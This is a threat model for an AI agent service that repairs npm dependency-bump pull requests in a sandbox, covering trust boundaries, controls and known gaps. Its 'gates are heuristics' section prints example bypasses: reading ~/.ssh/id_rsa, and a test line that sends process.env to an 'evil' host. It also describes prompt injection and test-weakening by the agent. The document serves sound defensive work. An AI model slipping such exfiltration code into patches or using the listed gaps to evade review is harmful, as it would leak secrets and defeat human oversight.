# Threat model

Scope: Release 2 of durable-upgrade-agent. The service takes a failing Dependabot or Renovate npm pull request,
repairs the project code in a container, verifies the fix outside the model, proposes the patch in a PR comment,
publishes one commit after a writer approves its hash, waits for CI and a human review, and never merges.

Measurements cited here are from [`spike/RESULTS.md`](../spike/RESULTS.md) and the live record
[`results/live/ddra-scratch-pr1.json`](../results/live/ddra-scratch-pr1.json).

## Assets

| Asset | Where it lives | Why it matters |
|---|---|---|
| GitHub App private key | Operator's disk, path in `DDRA_GITHUB_PRIVATE_KEY_PATH` | Mints installation tokens that can write to every installed repo. |
| Installation tokens | Control-plane memory only | Can create commits and comments on the PR's repo. |
| Webhook secret | `DDRA_WEBHOOK_SECRET` | Lets an attacker forge events if leaked. |
| Anthropic API key | `ANTHROPIC_API_KEY` | Spends money. |
| Repo CI secrets | The target repo's GitHub settings | Exposed if untrusted code runs in a CI job that has them. |
| The target branch | GitHub | A wrong or duplicate commit lands on someone's PR. |
| Ledger and run state | Postgres | Decides whether a write already happened. If wrong, we write twice or never. |
| Budget | `usage_records` in Postgres (one row per paid call) | Caps paid spend. |

## Trust boundaries

1. **Webhook (GitHub → service).** Anyone can send HTTP requests to the endpoint. Only signed requests are trusted.
2. **Repo content (PR → sandbox and model).** Source files, tests, `package.json`, the lockfile and the code of every
   installed package are attacker-controlled. This includes the new version of the bumped package.
3. **Model output (model → control plane).** Tool calls and proposed edits are untrusted. Repo content can contain
   prompt injection, so the model's output is treated as attacker-influenced.
4. **CI (our commit → GitHub Actions).** Once a commit is on the branch, the repo's workflows run it with whatever
   permissions and secrets the workflows grant.

The control plane (webhook handler, DBOS workflows, ledger, publisher) is trusted. It holds the tokens. The sandbox
and the model never see them.

## Threats and controls

| # | Boundary | Threat | Control |
|---|---|---|---|
| T1 | Webhook | Forged event starts a run or approves a patch. | Bodies over 5 MB are refused before they are read in full (`src/ddra/app/webhooks.py`). Check `X-Hub-Signature-256` against the webhook secret before storing anything. Approval is read back from GitHub's API, not taken from the payload. |
| T2 | Webhook | Duplicate or replayed deliveries start several runs. | `webhook_inbox` keys on `X-GitHub-Delivery`. One non-terminal run per PR (partial unique index). Run ID `ddra:v1:{repo}:{pr}:{initial_head_sha}`. A late or repeated `opened`/`synchronize` never redoes a head. The signature covers the body, not the delivery id, so a captured signed body can be re-sent under a new id: for `reopened`, the only action that may give a handled head a new run, the signed `updated_at` must be later than that head's newest run, and a head gets at most 3 runs; refusals are audit events (`src/ddra/storage/reopen_guard.py`). A replayed `opened`/`synchronize` body starts nothing. |
| T3 | Webhook | Our own push looks like a new head and triggers a new run. | A head recorded as `result_sha` in our ledger only wakes the existing run; it never starts a new one. |
| T4 | Webhook | A lost webhook leaves a run waiting forever. | Waits use `DBOS.recv` with a poll timeout of at most 15 minutes, then re-read GitHub (`src/ddra/workflows/waits.py`). The deadline is read through a step, so it survives a restart (spike A measured this with `recv_async`). |
| T5 | Repo content | Package or test code reads secrets from the environment. | The sandbox gets no tokens or keys. Spike B probe: 0 secret-like env vars in the container. |
| T6 | Repo content | Code reaches the network to exfiltrate data or fetch a payload. | Repo code always runs with `--network none`. Spike B: outbound HTTPS and DNS blocked. Install (`npm ci --ignore-scripts`) runs on an internal network whose only way out is a per-run proxy that allows `CONNECT registry.npmjs.org:443` and logs every request; the hostile-network suite checks other hosts, cloud metadata, the Docker host and DNS are unreachable. |
| T7 | Repo content | Install scripts run attacker code at install time. | `npm ci --ignore-scripts`. Every `.npmrc` is left out of the install volume and npm's user and global config point at paths that cannot exist; a PR that touches an `.npmrc` goes to `NEEDS_HUMAN` (`src/ddra/security/npmrc_check.py`). Preflight flags `hasInstallScript`, missing integrity and non-registry `resolved` URLs in the lockfile diff. |
| T8 | Repo content | Code escapes or abuses the container. | Non-root user, `--cap-drop ALL`, `no-new-privileges`, read-only root, pids/memory/CPU limits, `--ulimit fsize` (512 MiB per file). Images pinned by digest (`src/ddra/core/images.py`, the helper and proxy images, Postgres). Spike B: uid 10001, CapEff 0, NoNewPrivs 1. |
| T9 | Repo content | A hung, forking or disk-filling test blocks the worker or the host. | A check has no disk volume: the tree and `node_modules` are copied into a 4 GiB tmpfs work area whose size is added to the container's memory limit, and `/tmp` is a 768 MiB tmpfs, so a test that writes without end gets "No space left on device" and nothing reaches the Docker disk Postgres shares (`src/ddra/sandbox/checks.py`; `tests/sandbox/test_escape.py` writes past a 64 MiB cap). Each file is also capped by `--ulimit fsize` (512 MiB). The install writes `node_modules` to a disk volume, but only npm writes there (no repository code runs during the install); the copy to the host is capped in bytes and entries (`src/ddra/sandbox/volumes.py`). In-container `timeout` (spike B: rc 124 on a hung command), pids limit, deterministic container names, `docker rm -f` before each run, startup sweep that spares in-flight runs (`src/ddra/sandbox/sweep.py`). |
| T10 | Repo content | A test run changes files on disk, and those bytes get published. | The canonical tree lives in the control plane. Only edits made through the agent's tools, checked with `before_sha256`, are published. Each check gets a fresh work area that disappears with its container. |
| T11 | Repo content | The PR changes `scripts` so "the tests" do something else. | Test commands come from the base branch. In the root `package.json`, head `scripts`, `packageManager`, `engines`, embedded test-runner config (`jest`, `mocha`, `ava`, `c8`, `nyc`, `tap`, `vitest`, `babel`) and resolution fields (`overrides`, `resolutions`, `type`, `exports`, `imports`, `main`, `workspaces`) must equal base, and so must the scripts of every nested (workspace) `package.json`, else `NEEDS_HUMAN` (`src/ddra/security/scripts_check.py`). Not covered: separate config files the PR changes (`jest.config.js`, `.mocharc.yml`, ...) and files those scripts call. |
| T12 | Model output | The agent writes to CI config, manifests, tool config or git internals. | Write allowlist (`src/ddra/sandbox/path_policy.py`): only JS/TS source and test files, outside protected and hidden folders; never a hidden file (`.pnp.cjs`, `.eleventy.js`), a tool config file named as one (`jest.config.js`, `.eslintrc.js`, `config/jest/...`) or a test harness file (`jest.setup.js`, `setupTests.ts`, `test/setup.js`, `global-setup.mjs`, `jest-preset.js`). JSON, YAML, `package.json`, the lockfile and `.npmrc` are all refused. Paths with control or other hidden characters are refused. `edit_file` can only change a file that already exists. Still writable, because nothing in the path says what they are: a file a `scripts` entry runs (`scripts/test.js`), `__mocks__/` files, a custom harness under another name. Symlinks and submodules are skipped at checkout (the tarball's links are dropped silently, not reported), so the agent never sees them. |
| T13 | Model output | The agent reads or writes outside the repo through paths. | Tools accept repo-relative paths. `/sandbox/repo/...` is mapped to repo-relative; any other absolute path, and any `..`, is refused. |
| T14 | Model output | The agent "fixes" the failure by weakening tests (`.skip`, deleted assertions). | Patch integrity rules (`src/ddra/security/patch_integrity.py`, `js_rules.py`) send to a human a patch that adds `.skip`/`.only` (also through bracket access, a parenthesised or destructured test function, `if (false)`, `it.each([])`), fewer or trivial assertions, a redefined `it`/`expect`/`assert` or a `Proxy`, an added `process.exit` (also through an alias), an early `return` in a test, empty or `void e` catches, `any` casts and suppression comments. These are text patterns over code with strings and comments removed, not a parser: see "The gates are heuristics" below for forms they miss. Test rules apply to a file named like a test or one that declares tests. Verification runs outside the model on base, head, and head plus patch. |
| T15 | Model output | Prompt injection makes the agent spend without limit. | Per-run dollar cap (default $2), at most 25 model calls and 60 tool calls (`src/ddra/core/config.py`). Before each call the worst-case cost of one call must still fit. The spend charged is the sum of the run's usage rows, one per paid call, so a call paid again after a crash counts again. A model with no price is charged the worst case and stops the round. Gap: a call paid but killed before its row is written is not counted (at most one call per crash). |
| T16 | Model output | A patch passes our gates but is still wrong. | Under `approve_first` a writer reads the diff and approves its hash before the push; that human is the real control. After the push a human is meant to review the PR on GitHub; the service never merges. Just before the push the service reads the PR: if GitHub auto-merge is armed, it does not push and ends `NEEDS_HUMAN auto_merge_enabled`. Auto-merge armed after our push, merge queues and auto-approve workflows are not checked (see "What stays exposed"). Under `auto` no human sees the patch before the push and the gates are the only control. The false-accept rate is measured on hidden tests and published. |
| T17 | CI | Our commit runs in CI with repo secrets before anyone looked at it. | Default `approve_first`: we post the patch and its `patch_sha256` and push only after a human with write access approves that hash. An approval of an old hash or an old head is rejected. Live, 2026-12-13: our App's push did start a `pull_request` run with the normal Actions secrets (`results/live/ddra-scratch-pr1.json`), so this control matters. |
| T18 | CI / GitHub | A crash or lost response makes us push twice. | Ledger: record intent, read the branch, write with `expectedHeadOid`, and on any unclear answer reconcile by parent + `Ddra-Op` trailer before any retry. Spike D.1: GitHub creates a duplicate commit for identical content on a new head, and errors arrive as HTTP 200, so the publisher reads `errors[].type`. |
| T19 | Service | The service merges a PR. | No merge call exists in the code; `tests/unit/test_never_merge.py` fails if one appears under `src/`. The state machine has no merged state. |
| T20 | Model output | The approver approves something other than what they read: a cut diff, code hidden off-screen, invisible or look-alike characters, or the model's own description of the patch. | The proposal shows the real diff first, in a fence no repo text can close. Hidden characters are decided by Unicode category (controls, format and bidi characters, odd spaces, line separators, variation selectors, tag characters, Hangul fillers, braille blank: `src/ddra/approval/hidden_chars.py`) and shown as `\uXXXX` escapes in the diff and the summary. The model's summary comes after the diff, fenced, labelled model-written and unverified (`src/ddra/approval/proposal.py`). A patch that adds hidden characters, or adds non-ASCII characters to JS code outside strings and comments (Cyrillic or Greek look-alike letters, fullwidth punctuation; `src/ddra/security/lookalikes.py`), goes to `NEEDS_HUMAN` (`hidden_chars_added`), as does a diff that would be cut, a changed line over 300 characters or with 40+ blanks between code, or a patch over 100,000 bytes (`src/ddra/security/diff_limits.py`). File names with control characters are refused (T13). Known gap: the diff is taken against GitHub's tarball of the head, which `.gitattributes` (`export-subst`, `ident`, `eol`) can make differ from the git blobs the commit replaces, so the commit can change lines the diff does not show; those lines are repo content, not model output. |
| T21 | Repo content | Repo, dependency or CI text poses as instructions to the model. | Such text, and every tool result, is wrapped in `<untrusted-…>` tags with a random nonce recorded per round; `<untrusted` inside the data is escaped (`src/ddra/agent/prompt.py`). The labels are not the defence; T12 to T16 are. |
| T22 | Repo content | A PR title names a different package than the one bumped, to steer gates such as the sensitive-package rule. | Bumped packages are read from the base and head lockfiles, never the title (`src/ddra/security/bumps.py`, used in preflight in `src/ddra/workflows/checkout_steps.py`). Names and versions are validated (`src/ddra/security/npm_names.py`). |
| T23 | Repo content | A huge or crafted tarball fills the disk or overwrites files on a case-insensitive host. | Checkout caps archive size, unpacked size and file count, and refuses paths that differ only in case or Unicode form (`src/ddra/github/checkout.py`). |
| T24 | Model output | A model-written search pattern hangs the control plane (ReDoS). | `search_code` runs patterns on RE2 (`google-re2`), whose matching time is linear in the text: no pattern can backtrack. Backreferences and lookaround, which RE2 cannot run, are a tool error. Patterns are capped at 200 characters, each line is searched for at most 2,000 characters, a search stops after 2 s, and results are capped at 50 matches (`src/ddra/agent/code_search.py`; `tests/unit/test_search_code.py` runs `.*.*.*z` and `(a+)+$` on 2,000-character lines while another thread keeps running). |
| T25 | Operator machine | A web page talks to the one-off App setup server on localhost. | `ddra-setup-app` answers only requests whose `Host` is exactly `127.0.0.1:<port>`, and writes the key with mode 0600 without following links (`src/ddra/live/setup_app.py`). |
| T26 | Service | A crash after our push frees the PR for a second write. | An unexpected error after the ledger shows a pushed or attempted commit ends `NEEDS_HUMAN` (with the commit sha when known), never `FAILED` (`src/ddra/storage/runs.py`, `end_after_error`). |
| T27 | Repo content | A test file sends data out once our commit runs in CI. | Not covered by the gates: egress rules apply to source files and to files named like tests that declare no tests (`lib/test.js`, test helpers), but not to real test files, which legitimately start servers, spawn CLIs and read `process.env`. Under `approve_first` the writer sees such a line in the diff; under `auto` nothing stops it, and CI runs it with the repo's secrets. |

## The gates are heuristics

The patch gates (egress rules, test-weakening rules, hidden and look-alike characters, long lines, the write
allowlist) are text patterns over JavaScript with comments and strings removed. They are not a parser and they do
not run the code. They catch the forms we and a security review thought of, and each is tested
(`tests/unit/security/`, `tests/unit/test_gate_composition.py`), but they have known bypasses and certainly unknown
ones. Examples that pass every gate today:

- Egress through a name the rules do not list: `require('fs').readFileSync(os.homedir() + '/.ssh/id_rsa')` in a
  source file (`fs` and `os` are allowed, because real repairs use them), or a global looked up by a name the
  patch computes (`const go = Reflect.get(globalThis, name); go(url)`).
- Test weakening by changing what a test checks rather than how: `expect(f()).toBe(1)` changed to
  `expect(f()).toBe(f())`, or a test helper that a test calls changed to return early.
- A test file that adds `require('https').get('https://evil/?' + JSON.stringify(process.env))`: test files that
  declare tests are exempt from the egress rules (T27).

What that means per push policy:

- Under `DDRA_PUSH_POLICY=approve_first` (the default) the human approver is the real control. The gates decide
  whether a patch may be proposed for approval at all, and every finding sends it to `NEEDS_HUMAN`; they are defence
  in depth in front of a person who reads the exact diff and types its hash.
- Under `auto` these gates are the only control between model output and a commit that CI runs with the repo's
  secrets. Use `auto` only where CI holds no secrets worth protecting and the default branch requires a human review.

## What stays exposed

Items 1 to 4 exist whether or not this service runs; we do not control them. Items 5 to 12 are about this service
itself. Approve-before-push covers only our own push. It does not replace limits on what CI can do.

1. **A bump PR already runs new package code in CI before we act.** Renovate and Dependabot PRs trigger the repo's
   workflows on their own. The new package version, and any test or build code that loads it, runs then.
2. **`pull_request_target` and `workflow_run` workflows.** These run in the base repo's context, with its secrets
   and a write-capable token. If such a workflow checks out PR code, any commit on the PR (ours included) runs with
   those privileges. Preflight lists these workflows on the base branch and writes the list into the run's audit
   events. It is advisory, not a gate, and there is no report UI for it yet.
3. **Broad default `GITHUB_TOKEN` permissions.** Repos that never set `permissions:` may give every job a token that
   can write to contents, PRs and more.
4. **A human "Re-run" runs with secrets.** Spike D: Dependabot's first run of PR #1 showed the probe secret absent
   (it was not set yet). After the owner set it in both the Actions and Dependabot secret stores and clicked
   "Re-run", the run showed the secret present, with `triggering_actor` the owner. So anyone with write access who
   re-runs CI on a PR that carries our commit runs that commit with secrets. Approve-first does not prevent this.
5. **The install can reach the npm registry.** Since Release 2 the install network is an internal macvlan network
   (an internal bridge still let containers reach the Docker host) with one way out: a proxy that tunnels only to
   `registry.npmjs.org:443`. A lockfile entry `resolved` to any other host fails. What stays: anything the registry
   serves, the proxy's own DNS lookup, and the macvlan setup is tested on Docker Desktop only (not rootless Docker,
   not a Linux CI runner yet). Nothing yet acts on the proxy's request log.
6. **No signature, provenance, SBOM or OSV checks.** Out of scope. A malicious package version that passes the
   tests is not detected by this service.
7. **The model provider sees repo content.** Source files and test output are sent to the Anthropic API.
8. **Our own push gets the normal Actions secrets once approved.** Verified live on 2026-12-13
   (`results/live/ddra-scratch-pr1.json`): the App's commit on a Dependabot branch started a `pull_request` run
   with "Secret source: Actions", and the dummy probe secret was present. Approve-first means a human has seen the
   patch first; it does not limit what CI does with it.
9. **Every Dependabot or Renovate PR starts a run, even when its CI is green.** Such a run installs dependencies
   and runs the tests once in the sandbox, then ends `NEEDS_HUMAN` (`tests_pass_in_sandbox`).
10. **The partial-migration check skips `vendor/`, `dist/` and `build/` folders**, and counts an import of a
    vendored copy (`.../vendor/<package>`) as an import of the package (`src/ddra/security/importers.py`). A copy
    of the package under another path is not seen.
11. **Auto-merge is checked only once, before the push.** If auto-merge is armed on the PR at that moment the run
    hands over (`auto_merge_enabled`). Auto-merge armed after our push (for example by a workflow keyed on the PR
    author, which stays `dependabot[bot]`), merge queues and auto-approve workflows are not checked: they can merge our
    commit once CI is green, with no PR review. Under `approve_first` one writer has approved the patch hash; under `auto` nobody has seen it.
12. **Spend caps are per run, plus an optional global daily cap.** `DDRA_BUDGET_USD_PER_DAY` sums every run's usage
    rows over the last 24 hours before each call; it is off by default. There is no per-repo cap and no limit on
    concurrent runs, and runs in parallel can each pass the daily check before either writes its row, so the cap can
    be overshot by about one call per concurrent run.

### Operator guidance

- Set a top-level `permissions:` block in every workflow, starting from `contents: read`, and grant more per job only
  where needed.
- Put deploy keys and other sensitive secrets behind environments with required reviewers. A re-run or a new
  commit then cannot reach them without a human approval.
- Avoid `pull_request_target` and `workflow_run` workflows that check out or run PR code.
- Protect the default branch and require a human review to merge. The service never merges, but branch protection
  makes that hold for every other actor too.
- Disable GitHub auto-merge for Dependabot and Renovate PRs on repos the service is installed on (or require a
  review that auto-merge cannot satisfy). The service checks it only once, just before its push.
- Keep `DDRA_PUSH_POLICY=approve_first` unless CI holds no secrets worth protecting. The setting applies to every
  repo the service is installed on, so `auto` is safe only if that holds for all of them.
